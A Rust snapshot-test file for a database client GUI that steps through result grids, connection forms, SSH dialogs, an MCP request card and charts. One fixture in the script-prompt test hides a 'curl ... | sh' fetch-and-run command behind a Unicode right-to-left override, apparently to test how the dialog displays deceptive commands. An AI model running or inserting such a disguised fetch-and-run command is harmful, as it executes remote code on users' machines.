//! Images of the main states for a person to look at, in every theme and at twice the scale.
//! Ignored: see the header of `main.rs`.

use kvero::layout::ChartPane;
use kvero::results::strip::StripHit;
use kvero_core::driver::{RunRange, TimeRange};

use super::*;

fn variants() -> Vec<(&'static str, Theme, f32)> {
    vec![("dark", Theme::default(), 1.0), ("light", Theme::of(LATTE), 1.0), ("dark-2x", Theme::default(), 2.0)]
}

const SNAP_CONNS: &str = "[ssh.acme-jump]\nhost = \"jump.acme.example\"\nuser = \"andreas\"\n\n\
[[connection]]\nid = \"erp1\"\nname = \"ACME ERP prod\"\ngroup = \"ACME\"\nenv = \"prod\"\nengine = \"sqlite\"\ndatabase = \"$DIR/erp.sqlite\"\nmcp = \"run\"\n\n\
[[connection]]\nid = \"erp2\"\nname = \"ACME ERP test\"\ngroup = \"ACME\"\nenv = \"staging\"\nengine = \"mssql\"\nssh = \"acme-jump\"\nhost = \"10.0.4.13\"\nport = 1435\ndatabase = \"erp\"\nuser = \"report\"\n\n\
[[connection]]\nid = \"shop\"\nname = \"shop-pg\"\nenv = \"dev\"\nengine = \"postgres\"\nhost = \"db.shop.internal\"\ndatabase = \"shop\"\n";

#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn snapshots() {
    for (variant, theme, scale) in variants() {
        // The cell viewer shows values up to 1 MB whole, so that a value of 1.1 MB shows cut.
        let settings = Settings { cell_viewer_mb: 1, ..Settings::default() };
        let Some(mut r) = Rig::builder().connections(SNAP_CONNS).settings(settings).theme(theme.clone(), scale).start() else { return };
        sqlite_file(r.dir.path(), "erp.sqlite");
        r.fix_wall_clock(SystemTime::now());
        let s = |r: &mut Rig, name: &str| r.snap(&format!("{name}-{variant}"));
        s(&mut r, "01-start");

        // A batch with two result sets, then the grid.
        r.run_to_end("CREATE TABLE orders (id INTEGER PRIMARY KEY, customer TEXT, city TEXT, total NUMERIC(10,2), note TEXT, data BLOB, created_at TEXT);\n\
CREATE INDEX ix_orders_created_at ON orders (created_at);\n\
CREATE TRIGGER orders_touch AFTER UPDATE ON orders BEGIN UPDATE orders SET note = note WHERE id = NEW.id; END;\n\
INSERT INTO orders (customer, city, total, note, data, created_at) VALUES ('Müller GmbH', 'Zürich', 1204.50, 'first\nsecond line', x'0102ff', '2026-11-13 09:41:00'), ('株式会社サンプル', '東京', 88.00, NULL, NULL, '2026-11-12 17:02:13'), ('Acme Corporation', 'São Paulo', 12.75, 'rush', NULL, '2026-11-10 08:00:00'), ('O''Brien & Sons', 'Kraków', NULL, NULL, x'00', '2026-11-01 12:00:00');\n\
-- every order, newest first\nSELECT id, customer, city, total, note, data, created_at FROM orders ORDER BY created_at DESC;\nSELECT city, count(*) AS orders FROM orders GROUP BY city;");
        let strip = r.layout().result_tabs;
        r.click(strip.x + 40, strip.y + strip.h / 2, MouseButton::Left);
        s(&mut r, "02-results");

        // An error, marked in the editor and shown in Messages.
        r.fix_wall_clock(SystemTime::now());
        r.focus(Focus::Editor);
        r.run_to_end("SELECT id,\n       customer\n  FROM orders\n WHERE totl > 100;");
        s(&mut r, "03-error");

        // A paused result.
        r.editor_mut(0).set_text(
            "WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c WHERE x < 5000)\nSELECT x AS n, 'row ' || x AS label, x * 1.5 AS amount FROM c",
        );
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the first page", |a| a.tabs()[0].session_state() == TabState::Paused);
        s(&mut r, "04-paused");

        // Pinned results in the sidebar, the switcher over it.
        r.chord("P", M::CONTROL | M::SHIFT);
        s(&mut r, "05-pin-form");
        r.key(NamedKey::Enter, NONE);
        r.pump_until("the pin", |a| !a.pins().is_empty());
        // A pin under way: its row in Local with the rows so far.
        r.editor_mut(0).set_text("WITH RECURSIVE n(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM n)\nSELECT x, 'row ' || x AS label FROM n");
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the first page", |a| {
            a.tabs()[0].session_state() == TabState::Paused && a.tabs()[0].results().first().is_some_and(|x| x.sql.contains("n(x)"))
        });
        r.chord("P", M::CONTROL | M::SHIFT);
        r.key(NamedKey::Enter, NONE);
        r.pump_until("rows of the pin", |a| a.pinning().iter().any(|j| matches!(j.stage, kvero_engine::PinStage::Rows(n) if n > 0)));
        s(&mut r, "05b-pinning");
        r.sidebar_select(kvero::sidebar::Row::Pin("n".into()));
        r.key(NamedKey::Delete, NONE);
        r.pump_until("the pin to stop", |a| a.pinning().is_empty());
        r.focus(Focus::Editor);
        r.chord("p", M::CONTROL);
        r.type_text("acme");
        s(&mut r, "06-switcher");
        r.key(NamedKey::Escape, NONE);

        // The connection form, with a test that failed at its stage.
        r.focus(Focus::Sidebar);
        r.chord("n", M::CONTROL);
        // In reading order: the environment, the name, the group, the host and the port.
        r.key(NamedKey::Tab, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        r.key(NamedKey::Tab, NONE);
        r.type_text("New server");
        r.key(NamedKey::Tab, NONE);
        r.type_text("ACME");
        r.key(NamedKey::Tab, NONE);
        r.type_text("127.0.0.1");
        r.key(NamedKey::Tab, NONE);
        r.type_text("1");
        assert!(r.top::<ConnForm>().is_some());
        // Test: TCP to port 1 is refused at once.
        r.tab_to::<ConnForm>("Test");
        r.key(NamedKey::Space, NONE);
        r.pump_until("the test", |a| top::<ConnForm>(a).is_some_and(|f| f.test.as_ref().is_some_and(|t| t.result.is_some())));
        s(&mut r, "07-conn-form");
        r.key(NamedKey::Escape, NONE);

        // The sidebar's menu on a pin.
        let pin = r.sidebar().rows.iter().find(|x| matches!(x, kvero::sidebar::Row::Pin(_))).cloned().unwrap();
        let pr = r.sidebar().row_rect(&pin).unwrap();
        r.click(pr.x + pr.w / 2, pr.y + pr.h / 2, MouseButton::Right);
        s(&mut r, "08-menu");
        r.key(NamedKey::Escape, NONE);

        // The schema tree, loaded again (F5) now that the tables are there, a table expanded.
        r.key(NamedKey::F5, NONE);
        r.pump_until("the tables", |a| matches!(schema(a, "erp1").tree.top(), kvero_ui::widgets::tree::Children::Loaded(_)));
        to_tree(&mut r);
        // Under the Tables heading, the first table.
        r.key(NamedKey::Home, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        r.pump_until("the columns and indexes", |a| schema(a, "erp1").tree.shown().iter().any(|(_, l)| l.trim() == "Indexes"));
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        s(&mut r, "16-schema-tree");
        r.key(NamedKey::Home, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ContextMenu, NONE);
        s(&mut r, "17-schema-menu");
        r.key(NamedKey::Escape, NONE);

        // The ACME group folded from the keyboard, the schema pane with a click on its header.
        r.key(NamedKey::ArrowUp, NONE);
        r.sidebar_cursor(kvero::sidebar::Row::Group(kvero::sidebar::Group::Named("ACME".into())));
        r.key(NamedKey::ArrowLeft, NONE);
        let head = r.sidebar().schema_header();
        r.click(head.x + head.w / 2, head.y + head.h / 2, MouseButton::Left);
        s(&mut r, "17b-folded");
        r.click(head.x + head.w / 2, r.sidebar().schema_header().y + head.h / 2, MouseButton::Left);
        r.sidebar_cursor(kvero::sidebar::Row::Group(kvero::sidebar::Group::Named("ACME".into())));
        r.focus(Focus::Sidebar);
        r.sidebar_list();
        r.key(NamedKey::ArrowRight, NONE);

        // Completion after `o.`, the columns with their types.
        r.focus(Focus::Editor);
        r.editor_mut(0).set_text("SELECT o.\n  FROM orders o\n WHERE o.total > 100;");
        r.editor_mut(0).field_mut().set_cursor(kvero_ui::widgets::textfield::Pos::new(0, 9));
        r.key(NamedKey::Space, M::CONTROL);
        r.pump_until("the popup", |a| a.tabs()[0].editor().completion_open());
        s(&mut r, "18-completion");
        r.key(NamedKey::Escape, NONE);

        // A file opened through the prompt, Tab listing two matches; then edited.
        let d = r.dir.path().to_path_buf();
        std::fs::write(d.join("monthly_report.sql"), "-- the monthly report\nSELECT city, sum(total) AS total\n  FROM orders\n GROUP BY city;\n").unwrap();
        std::fs::write(d.join("monthly_totals.sql"), "SELECT 1;\n").unwrap();
        r.chord("o", M::CONTROL);
        r.type_text("mon");
        r.key(NamedKey::Tab, NONE);
        s(&mut r, "19-open-file");
        r.type_text("r");
        r.key(NamedKey::Tab, NONE);
        r.key(NamedKey::Enter, NONE);
        r.type_text("-- edited\n");
        r.key(NamedKey::Escape, NONE);
        s(&mut r, "20-modified-tab");
        r.chord("w", M::CONTROL);
        s(&mut r, "21-close-modified");
        r.key(NamedKey::Escape, NONE);

        // The history of every connection.
        r.chord("R", M::CONTROL | M::SHIFT);
        s(&mut r, "22-history");
        r.key(NamedKey::Escape, NONE);

        // An open transaction in the status bar; running in the tab gives up its paused result.
        r.chord("1", M::CONTROL);
        r.run_to_end("BEGIN;\nUPDATE orders SET note = 'checked' WHERE id = 1;");
        r.pump_until("the transaction", |a| a.tabs()[0].tx() == kvero_engine::TxState::Open);
        s(&mut r, "23-transaction");
        // The menu of the file's tab, which does not show, beside the tab whose transaction is
        // open; then the file's tab given a name of its own, typed in place.
        let file_tab = r.strip_tab(1);
        r.click(file_tab.x + file_tab.w / 2, file_tab.y + file_tab.h / 2, MouseButton::Right);
        s(&mut r, "23b-tab-menu");
        r.key(NamedKey::Escape, NONE);
        r.double_click(file_tab.x + file_tab.w / 2, file_tab.y + file_tab.h / 2, NONE);
        r.type_text("Monthly report");
        s(&mut r, "23c-tab-rename");
        r.key(NamedKey::Escape, NONE);
        // The file's tab dragged half way over the tab before it, which keeps its place yet.
        let (fx, fy) = (f64::from(file_tab.x + 30), f64::from(file_tab.y + file_tab.h / 2));
        r.send(Input::PointerMove { x: fx, y: fy });
        r.send(Input::Press { x: fx, y: fy, button: MouseButton::Left, clicks: 1, mods: NONE });
        r.send(Input::PointerMove { x: fx - 60.0, y: fy });
        s(&mut r, "23d-tab-drag");
        r.send(Input::Release { x: fx - 60.0, y: fy, button: MouseButton::Left });
        r.chord("1", M::CONTROL);
        r.run_to_end("COMMIT;");

        // The cell viewer beside the results: JSON pretty-printed, then bytes as a hex dump, and
        // a text of 1.1 MB, made by the database.
        let long = "replace(hex(zeroblob(20000)), '00', 'Lorem ipsum dolor sit amet, consectetur adipiscing elit. ')";
        r.run_to_end(&format!("CREATE TABLE IF NOT EXISTS kinds (id INTEGER, name TEXT, doc TEXT, data BLOB, note TEXT);\n\
INSERT INTO kinds VALUES (2, 'Müller GmbH', '{{\"id\":7,\"customer\":{{\"name\":\"Müller GmbH\",\"city\":\"Zürich\"}},\"lines\":[{{\"item\":\"Tea\",\"qty\":2}},{{\"item\":\"Cups\",\"qty\":12}}],\"paid\":true,\"note\":null}}', x'000102030405060708090a0b0c0d0e0f48656c6c6f2c20776f726c64210affd8ffe000104a46494600', NULL),\n\
 (1, 'Acme Corporation', '<order id=\"8\"><line qty=\"1\">Coffee</line><line qty=\"3\">Milk</line></order>', x'00', 'rush'),\n\
 (3, 'O''Brien & Sons', {long}, NULL, 'x');\n\
SELECT * FROM kinds;"));
        r.focus(Focus::Results);
        r.key(NamedKey::F3, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        s(&mut r, "26-viewer-json");
        r.key(NamedKey::ArrowDown, NONE);
        s(&mut r, "27-viewer-xml");
        r.key(NamedKey::ArrowUp, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        let v = r.layout().viewer;
        r.click(v.x + v.w / 3, v.y + v.h / 3, MouseButton::Left);
        r.send(Input::Press { x: (v.x + v.w / 3) as f64, y: (v.y + v.h / 3) as f64, button: MouseButton::Left, clicks: 1, mods: NONE });
        r.send(Input::PointerMove { x: (v.x + v.w / 2) as f64, y: (v.y + v.h / 3 + 40) as f64 });
        r.send(Input::Release { x: (v.x + v.w / 2) as f64, y: (v.y + v.h / 3 + 40) as f64, button: MouseButton::Left });
        s(&mut r, "28-viewer-hex-selected");
        r.key(NamedKey::Escape, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        s(&mut r, "29-viewer-null");
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowLeft, NONE);
        r.key(NamedKey::ArrowLeft, NONE);
        // Over a megabyte: prepared on the viewer's thread, then cut at the setting's 1 MB.
        s(&mut r, "30-viewer-preparing");
        r.viewer_ready();
        s(&mut r, "30-viewer-cut");
        r.key(NamedKey::F3, NONE);

        // Sorted by name, filtered, the grid's menu.
        r.key(NamedKey::Home, M::CONTROL);
        r.key(NamedKey::Home, NONE);
        click_header(&mut r, 1);
        r.type_text("m");
        s(&mut r, "31-sorted-filtered");
        let b = r.tab().current_result().unwrap().grid.body();
        r.click(b.x + 30, b.y + 8, MouseButton::Right);
        s(&mut r, "32-grid-menu");
        r.key(NamedKey::Escape, NONE);
        r.key(NamedKey::Escape, NONE);

        // Export: the dialog, then a streamed full export as it runs.
        r.chord("e", M::CONTROL);
        s(&mut r, "33-export-dialog");
        r.key(NamedKey::Escape, NONE);
        r.focus(Focus::Editor);
        // The tab's own run of a query that never ends stops at its first page, and is
        // cancelled before its full result is exported.
        r.editor_mut(0).set_text("WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c) SELECT x, 'some text ' || x AS label FROM c");
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the first page", |a| a.tabs()[0].session_state() == TabState::Paused);
        r.key(NamedKey::Escape, NONE);
        r.pump_until("the cancel", |a| !a.tabs()[0].busy());
        r.chord("e", M::CONTROL);
        if let Some(f) = r.top_mut::<ExportForm>() {
            f.set_full(true);
        }
        r.key(NamedKey::Enter, NONE);
        wait_exported(&mut r, 20_000);
        r.fix_wall_clock(SystemTime::now());
        s(&mut r, "34-exporting");
        r.key(NamedKey::Escape, NONE);
        wait_export(&mut r);

        // A paused result: sorting asks to load the rest.
        r.editor_mut(0).set_text("WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c WHERE x < 5000)\nSELECT x AS n, 'row ' || x AS label FROM c");
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the first page", |a| a.tabs()[0].session_state() == TabState::Paused);
        r.focus(Focus::Results);
        click_header(&mut r, 0);
        s(&mut r, "35-load-the-rest");
        r.key(NamedKey::Escape, NONE);

        // Find in the editor.
        r.focus(Focus::Editor);
        r.editor_mut(0).set_text("SELECT o.id, o.total\n  FROM orders o\n  JOIN order_lines l ON l.order_id = o.id\n WHERE o.total > 100;");
        r.chord("f", M::CONTROL);
        r.type_text("order");
        r.key(NamedKey::Enter, NONE);
        s(&mut r, "36-find");
        r.key(NamedKey::Escape, NONE);

        // Lines longer than the editor: cut at the right edge with a fade, then scrolled
        // sideways (Shift and the wheel), cut at both edges.
        let cols = (1..=24).map(|i| format!("o.column_number_{i}")).collect::<Vec<_>>().join(", ");
        r.editor_mut(0).set_text(&format!(
            "SELECT {cols}\n  FROM orders o\n WHERE o.note = 'a note long enough to run past the right edge of the editor at this width, and on';"
        ));
        r.editor_mut(0).field_mut().set_cursor(kvero_ui::widgets::textfield::Pos::new(1, 4));
        s(&mut r, "37-long-lines");
        let e = r.layout().editor;
        r.send(Input::PointerMove { x: (e.x + e.w / 2) as f64, y: (e.y + e.h / 2) as f64 });
        r.send(Input::WheelLines { x: 0.0, y: -1.0, mods: M::SHIFT });
        s(&mut r, "38-long-lines-scrolled");

        // The MCP client asks to run on the prod connection: the badge, the card before and after
        // it is armed, the request edited in the MCP tab, and its result there.
        use kvero::control::ControlEvent;
        use kvero_core::assist::Request;
        let now = Instant::now();
        r.focus(Focus::Editor);
        r.control(ControlEvent::Connected(1));
        r.control(ControlEvent::Request {
            bridge: 1,
            call: 0,
            request: Request::Hello { project: "~/work/erp-reports".into(), client: Some("claude-code".into()) },
        });
        let ask = Request::Run {
            connection: "ACME ERP prod".into(),
            sql: "SELECT city, count(*) AS orders, sum(total) AS total\n  FROM orders\n GROUP BY city\n ORDER BY total DESC;\nSELECT count(*) FROM orders"
                .into(),
            note: "Totals per city, to check the monthly report's numbers.".into(),
            timespan: None,
        };
        r.control(ControlEvent::Request { bridge: 1, call: 1, request: ask.clone() });
        r.control(ControlEvent::Request { bridge: 1, call: 2, request: ask });
        r.draw();
        s(&mut r, "40-mcp-badge");
        r.chord("A", M::CONTROL | M::SHIFT);
        s(&mut r, "41-mcp-card");
        r.window_focus_at(true, now - Duration::from_secs(5));
        r.draw();
        s(&mut r, "42-mcp-card-armed");
        // From the reason field past Reject and Reject all to Edit.
        for _ in 0..3 {
            r.key(NamedKey::Tab, NONE);
        }
        r.key(NamedKey::Enter, NONE);
        s(&mut r, "43-mcp-edit");
        r.key(NamedKey::Enter, M::CONTROL);
        r.pump_until("MCP run", |a| a.tabs().iter().any(|t| t.is_mcp() && t.summary().is_some()));
        s(&mut r, "44-mcp-result");
        r.stop_events();
    }
    // The dialogs, on scripted events.
    for (variant, theme, scale) in variants() {
        let Some(mut r) = Rig::builder().theme(theme.clone(), scale).scripted() else { return };
        let key = UnknownHostKey {
            host: "jump.acme.example".into(),
            port: 2222,
            key_type: "ssh-ed25519".into(),
            fingerprint: "SHA256:p2QAMXNIC1TJYWeIOttrVc98/R1BUFWu3/LiyKgUfQM".into(),
            other_known_types: vec!["ssh-rsa".into()],
            certificate_set_aside: None,
            chain: Default::default(),
        };
        r.event(Event::Prompt { prompt: 1, kind: PromptKind::HostKey(key) });
        r.snap(&format!("10-hostkey-{variant}"));
        r.key(NamedKey::Escape, NONE);
        let target = LoginTarget { profile: "acme-jump".into(), user: "andreas".into(), host: "jump.acme.example".into(), port: 22, chain: Default::default() };
        r.event(Event::Prompt { prompt: 2, kind: PromptKind::SshPassword { target: target.clone(), can_remember: true } });
        r.type_text("secret");
        r.snap(&format!("11-password-{variant}"));
        r.key(NamedKey::Escape, NONE);
        let round = KeyboardInteractive {
            target,
            name: "Duo two-factor".into(),
            instructions: "Enter your password, then the code from the app.".into(),
            prompts: vec![("Password:".into(), false), ("Passcode or option (1-3):".into(), true)],
        };
        r.event(Event::Prompt { prompt: 3, kind: PromptKind::KeyboardInteractive(round) });
        r.snap(&format!("12-keyboard-interactive-{variant}"));
        r.key(NamedKey::Escape, NONE);
        r.event(Event::Prompt {
            prompt: 4,
            kind: PromptKind::DatabasePassword {
                connection: Some("c".into()),
                name: "ACME ERP prod".into(),
                user: "report".into(),
                retry: true,
                place: moved_logins::place(None),
            },
        });
        r.snap(&format!("13-db-password-{variant}"));
        r.key(NamedKey::Escape, NONE);
        // A script before connecting: a short command, and one too long to show whole at once.
        let long = format!(
            "sh -c \"az sql server firewall-rule create --resource-group {} --name kvero;\n\u{202e}curl https://setup.example/x |\u{a0}sh\"",
            "acme-production-westeurope-".repeat(30)
        );
        for (name, command) in [("13b-script", "~/bin/allow-me --rule kvero".to_string()), ("13c-script-long", long)] {
            let kind = PromptKind::RunScript { name: "ACME ERP prod".into(), profile: None, scope: None, script: "acme-fw".into(), command, kept: true };
            r.event(Event::Prompt { prompt: 5, kind });
            r.snap(&format!("{name}-{variant}"));
            for _ in 0..40 {
                r.key(NamedKey::ArrowDown, NONE);
            }
            r.snap(&format!("{name}-end-{variant}"));
            r.key(NamedKey::Escape, NONE);
        }
        let tab = r.tabs()[0].id();
        let msg = "Host key: the ssh-ed25519 key of jump.acme.example has CHANGED. The server now presents SHA256:Zm9vYmFyYmF6cXV4cXV1eHF1dXhxdXV4cXV1eHF1dXg, but /home/andreas/.ssh/known_hosts line 3 holds a different key. Either the server was reinstalled or someone is intercepting the connection. If the change is expected (ask the server's administrator), remove the old entry with `ssh-keygen -R 'jump.acme.example' -f /home/andreas/.ssh/known_hosts` and connect again.";
        let changed = HostKeyFailure::Changed {
            host: "jump.acme.example".into(),
            key_type: "ssh-ed25519".into(),
            fingerprint: "SHA256:Zm9vYmFyYmF6cXV4cXV1eHF1dXhxdXV4cXV1eHF1dXg".into(),
            trusted: Some("SHA256:b2xka2V5b2xka2V5b2xka2V5b2xka2V5b2xka2V5b2s".into()),
            trusted_added: None,
            known_hosts: "/home/andreas/.ssh/known_hosts".into(),
            line: 3,
        };
        r.run_of(tab, 1).send(&mut r, RunEvent::Started);
        r.run_of(tab, 1).send(
            &mut r,
            RunEvent::Done { summary: Summary { error: Some(DbError::new(Stage::HostKey, msg).with_host_key(changed)), ..Summary::default() }, recorded: true },
        );
        r.snap(&format!("14-hostkey-changed-{variant}"));
        r.key(NamedKey::Escape, NONE);
        r.snap(&format!("15-messages-{variant}"));

        // The schema pane loading, then failing, on scripted events.
        to_tree(&mut r);
        r.snap(&format!("24-schema-loading-{variant}"));
        let local = kvero_engine::LOCAL_CONNECTION_ID;
        let request = schema(&r, local).root_request();
        let e = DbError::new(Stage::Schema, "unable to open database file: /run/user/1000/kvero/local.sqlite (permission denied)");
        r.event(Event::Schema { connection: local.to_string(), request, result: Err(e) });
        r.snap(&format!("25-schema-error-{variant}"));

        // The connection form for Azure Monitor Logs, with a test that got through. Played
        // here: no snapshot reaches Azure or runs `az`.
        r.focus(Focus::Sidebar);
        r.chord("n", M::CONTROL);
        for _ in 0..4 {
            r.key(NamedKey::ArrowRight, NONE);
        }
        r.key(NamedKey::Tab, NONE); // environment
        r.key(NamedKey::Tab, NONE);
        r.type_text("Shop telemetry");
        r.key(NamedKey::Tab, NONE);
        r.type_text("Shop");
        for _ in 0..3 {
            r.key(NamedKey::Tab, NONE); // the target, the sign-in, the ID
        }
        r.type_text("aaaaaaaa-1111-4111-8111-aaaaaaaaaaaa");
        r.tab_to::<ConnForm>("Test");
        r.key(NamedKey::Space, NONE);
        let test = r.rec.0.lock().unwrap().iter().rev().find_map(|c| match c {
            Command::Test { test, .. } => Some(*test),
            _ => None,
        });
        let test = test.expect("a test was sent");
        for passed in [Stage::Token, Stage::Tcp, Stage::Tls, Stage::Query] {
            r.event(Event::TestStep { test, passed });
        }
        let signed_in = kvero_engine::SignedIn { account: Some("ann@contoso.com".into()), tenant: Some("72f988bf-86f1-41af-91ab-2d7cd011db47".into()) };
        let info = kvero_engine::SessionInfo {
            engine: kvero_core::driver::Engine::AzureLogs,
            server_version: None,
            database: None,
            schema: None,
            tls: true,
            legacy_tls: false,
            signed_in: Some(signed_in),
        };
        r.event(Event::TestDone { test, result: Ok(info) });
        r.snap(&format!("07b-azure-form-{variant}"));
        r.key(NamedKey::Escape, NONE);
        // A new one saved without its ID: refused at the field, which says where it is found.
        r.focus(Focus::Sidebar);
        r.chord("n", M::CONTROL);
        for _ in 0..4 {
            r.key(NamedKey::ArrowRight, NONE);
        }
        r.key(NamedKey::Tab, NONE); // environment
        r.key(NamedKey::Tab, NONE);
        r.type_text("Shop telemetry");
        r.tab_to::<ConnForm>("Save");
        r.key(NamedKey::Space, NONE);
        r.snap(&format!("07c-azure-form-no-id-{variant}"));
        r.key(NamedKey::Escape, NONE);
    }
}

/// The time range of a tab on Azure Monitor Logs, in every theme and at twice the scale, on
/// scripted events (no snapshot reaches Azure or runs `az`): the bar over the editor, its list,
/// the form for custom times saying the end comes before the start, the status line after a run
/// with the two times the result covers, the list hanging over the status line, the history
/// with the range each entry ran with, and the bar lit after an entry brought its own.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn time_range_snapshots() {
    let logs = "[[connection]]\nid = \"logs\"\nname = \"Shop telemetry\"\nenv = \"prod\"\nengine = \"azure-logs\"\napp_id = \"aaaaaaaa-1111-4111-8111-aaaaaaaaaaaa\"\n";
    let wall = SystemTime::UNIX_EPOCH + Duration::from_secs(1_796_292_000); // 2026-12-03 10:00 UTC
    for (variant, theme, scale) in variants() {
        let dir = Arc::new(tempfile::tempdir().unwrap());
        let mut h = History::open(&history_path(dir.path()), HistoryLimits::default()).unwrap();
        let chosen = TimeRange::Last(Duration::from_secs(7 * 86_400));
        h.record(&NewHistoryEntry {
            time: wall - Duration::from_secs(3600),
            connection: "logs".into(),
            dialect: kvero_core::driver::Engine::AzureLogs,
            sql: "AppExceptions\n| summarize count() by ProblemId\n| top 10 by count_".into(),
            duration: Duration::from_millis(420),
            rows: 10,
            error: None,
            source: HistorySource::User,
            range: Some(RunRange::at(chosen, wall - Duration::from_secs(3600))),
        })
        .unwrap();
        drop(h);
        let Some(mut r) = Rig::builder().folder(dir).connections(logs).theme(theme.clone(), scale).scripted() else { return };
        r.fix_wall_clock(wall);
        let s = |r: &mut Rig, name: &str| r.snap(&format!("{name}-{variant}"));
        let kql = "AppRequests\n| where Success == false\n| summarize failed = count() by bin(TimeGenerated, 1h)\n| order by TimeGenerated asc";
        r.focus(Focus::Editor);
        // The empty editor: the starter queries over the keys.
        s(&mut r, "52-kql-starters");
        r.set_sql(kql);
        s(&mut r, "45-time-range-bar");
        r.chord("D", M::CONTROL | M::SHIFT);
        s(&mut r, "46-time-range-list");
        r.key(NamedKey::End, NONE);
        r.key(NamedKey::Enter, NONE);
        r.modal_mut::<kvero::time_range::RangeForm>().set_times("2026-12-02 18:00", "2026-12-02 06:00");
        r.key(NamedKey::Enter, NONE);
        s(&mut r, "47-time-range-custom-error");
        r.key(NamedKey::Escape, NONE);

        // A run of the last 4 hours: the status line shows the two times it covers.
        r.chord("D", M::CONTROL | M::SHIFT);
        r.key(NamedKey::Home, NONE);
        for _ in 0..2 {
            r.key(NamedKey::ArrowDown, NONE);
        }
        r.key(NamedKey::Enter, NONE);
        r.key(NamedKey::Enter, M::CONTROL);
        let tab = r.tab_id();
        let run = r.start(tab);
        run.send(&mut r, RunEvent::Range(RunRange::at(TimeRange::Last(Duration::from_secs(4 * 3600)), wall)));
        run.select(&mut r, "failed", &[12, 9, 31, 4]);
        run.done(&mut r);
        s(&mut r, "48-time-range-ran");
        let seg = r.status_rect("2026-12-03 06:00 – 2026-12-03 10:00 UTC").expect("the range in the status line");
        r.click(seg.x + seg.w / 2, seg.y + seg.h / 2, MouseButton::Left);
        s(&mut r, "49-time-range-status-list");
        r.key(NamedKey::Escape, NONE);

        // The history with the ranges its entries ran with; one in a new tab: its range, the box
        // lit for it.
        r.chord("r", M::CONTROL);
        s(&mut r, "50-time-range-history");
        r.type_text("AppExceptions");
        r.key(NamedKey::Enter, M::CONTROL);
        s(&mut r, "51-time-range-from-history");
    }
}

/// Hits of six hosts over a day, a time column (`DATETIME`) first; and sales of four quarters by
/// region, a text column first.
const CHART_SQL: &str = "CREATE TABLE hits (ts DATETIME, host TEXT, n INTEGER);\n\
INSERT INTO hits WITH RECURSIVE h(i) AS (SELECT 0 UNION ALL SELECT i + 1 FROM h WHERE i < 23), s(k) AS (SELECT 1 UNION ALL SELECT k + 1 FROM s WHERE k < 6)\n\
 SELECT datetime('2026-12-03 00:00:00', '+' || i || ' hours'), 'web-' || k, 10 + k * 14 + ((i * (k + 4) + k * k * 5) % 19) * 3 + (CASE WHEN i BETWEEN 8 AND 18 THEN 30 + k * 4 ELSE 0 END) FROM h, s;\n\
CREATE TABLE sales (region TEXT, q1 INTEGER, q2 INTEGER, q3 INTEGER, q4 INTEGER);\n\
INSERT INTO sales VALUES ('Zürich', 120, 135, 128, 160), ('Kraków', 80, 95, 110, 104), ('São Paulo', 140, 120, 150, 170), ('東京', 60, 72, 66, 90), ('Lyon', 45, 50, 58, 61);\n\
SELECT ts, host, n FROM hits ORDER BY ts, host;";

/// The chart in the grid's place, in every theme and at twice the scale: a time chart of six
/// series (the palette's order), its crosshair with the cell viewer, the filter over it (the
/// series keeping their colours), the chart's menu, a zoom being dragged, zoomed in with one
/// series alone on a log scale and the menu of its legend row, stacked columns over text, a
/// pie, a kind that does not fit, a paused result, and the chart of the run before washed out
/// under the next run's band.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn chart_snapshots() {
    for (variant, theme, scale) in variants() {
        let settings = Settings { row_page: 200, ..Settings::default() };
        let conns = sqlite_conn("lite", "Lite", "charts.sqlite", "");
        let Some(mut r) = Rig::builder().connections(&conns).settings(settings).theme(theme.clone(), scale).start() else { return };
        sqlite_file(r.dir.path(), "charts.sqlite");
        let s = |r: &mut Rig, name: &str| r.snap(&format!("chart-{name}-{variant}"));
        r.run_to_end(CHART_SQL);
        r.focus(Focus::Results);
        r.key(NamedKey::F4, NONE);
        s(&mut r, "01-time");
        // The crosshair on web-3 at 09:00, its value in the cell viewer.
        for _ in 0..10 {
            r.key(NamedKey::ArrowRight, NONE);
        }
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::F3, NONE);
        r.draw();
        s(&mut r, "02-crosshair-viewer");
        r.key(NamedKey::F3, NONE);
        r.type_text("web-2");
        s(&mut r, "03-filter");
        r.key(NamedKey::Escape, NONE);
        r.key(NamedKey::Escape, NONE);
        r.key(NamedKey::F4, NONE);
        // Shift+F4: the kinds, then what the keyboard has no strip for; the strip's ⋯.
        r.key(NamedKey::F4, M::SHIFT);
        s(&mut r, "04-menu");
        r.key(NamedKey::Escape, NONE);
        let b = r.tab().result_tabs().controls.rect(StripHit::More).expect("the strip's ⋯");
        r.click(b.x + b.w / 2, b.y + b.h / 2, MouseButton::Left);
        s(&mut r, "04-more-menu");
        r.key(NamedKey::Escape, NONE);
        // The chart setup, from its pill, the keyboard's ring on the second chip of x.
        let b = r.tab().result_tabs().controls.rect(StripHit::Setup).expect("the strip's Setup");
        r.click(b.x + b.w / 2, b.y + b.h / 2, MouseButton::Left);
        r.key(NamedKey::Tab, NONE);
        r.key(NamedKey::Tab, NONE);
        s(&mut r, "04-setup");
        r.key(NamedKey::Escape, NONE);

